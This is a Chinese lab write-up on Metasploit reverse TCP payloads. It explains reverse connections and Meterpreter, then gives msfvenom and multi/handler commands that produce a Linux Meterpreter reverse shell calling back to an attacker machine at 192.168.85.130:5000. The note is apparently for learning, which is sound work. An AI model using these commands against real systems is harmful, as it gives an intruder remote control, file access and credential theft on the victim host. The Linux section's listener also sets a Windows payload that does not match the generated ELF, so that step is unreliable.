---
title: "MSF 反向 TCP 载荷"
date: 2026-12-04
categories: ["实验记录"]
tags: ["Metasploit", "反向连接", "Meterpreter", "载荷生成"]
slug: "msf-reverse-tcp-payload"
description: "Metasploit 反向 TCP 载荷的原理、msfvenom 生成方法，以及 Windows 与 Linux 双环境的完整复现过程"
---

## 前置知识

### 正向连接

攻击机主动去连靶机。前提：靶机有监听端口、允许外部接入；但防火墙、NAT 很容易挡住，现实里很难成功。

### 反向连接

**靶机主动发起 TCP 连接，去连攻击机（Kali）的监听端口。** 流程：

1. Kali 提前开好监听，等待连接；
2. Windows 靶机运行 payload.exe；
3. 靶机主动向外发起 TCP 请求，连接 `192.168.85.130:5000`；
4. 连接建立，Kali 拿到 Meterpreter 会话，控制靶机。

关键点：

`LHOST`：攻击机 IP，靶机要知道去哪里回连；

`LPORT`：攻击机上用来接收回连的端口；

Meterpreter：Metasploit 自带的后渗透代理，不是简单 cmd，支持上传下载、截屏、获取凭证等很多功能。

### msfvenom 是什么

`msfvenom` 是载荷生成工具，把 payload 封装成可执行文件（exe、elf、php 等），给目标运行。

## 具体实现过程

1. 查看 kali 的 IP

   ![](/img/msf-reverse-tcp-payload/image1.png)

2. Kali 上用 msfvenom 生成 payload.exe

   ![](/img/msf-reverse-tcp-payload/image2.png)

   - `-p windows/meterpreter/reverse_tcp`：选定载荷，规定木马的行为：Windows 上运行、Meterpreter、反向 TCP。
   - `LHOST=192.168.85.130`：回连地址，填 Kali 本机 eth0 地址，靶机要知道连哪里。
   - `LPORT=5000`：回连端口，Kali 后面就在这个端口监听，可以换成别的没被占用端口。
   - `-f exe`：输出格式为 Windows 可执行文件。
   - `-o /root/payload.exe`：输出保存位置，方便找到文件。

3. Kali 启动 msfconsole，开启 handler 监听

```plain
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.85.130
set LPORT 5000
exploit
```

   ![](/img/msf-reverse-tcp-payload/image3.png)

## 利用 linux 复现

1. Kali：生成 64 位 Linux 反向载荷

```plain
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.85.130 LPORT=5000 -f elf -o /home/kali/payload.elf
```

   ![](/img/msf-reverse-tcp-payload/image4.png)

2. Kali：开启简易 HTTP 服务

   ![](/img/msf-reverse-tcp-payload/image5.png)

3. Ubuntu 靶机操作

   下载 payload，添加执行权限，运行载荷

   ![](/img/msf-reverse-tcp-payload/image6.png)

4. Kali 开启 handler 监听

```plain
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.85.130
set lport 5000
exploit
```

5. 成功后出现 `meterpreter >` 提示符，拿到会话。
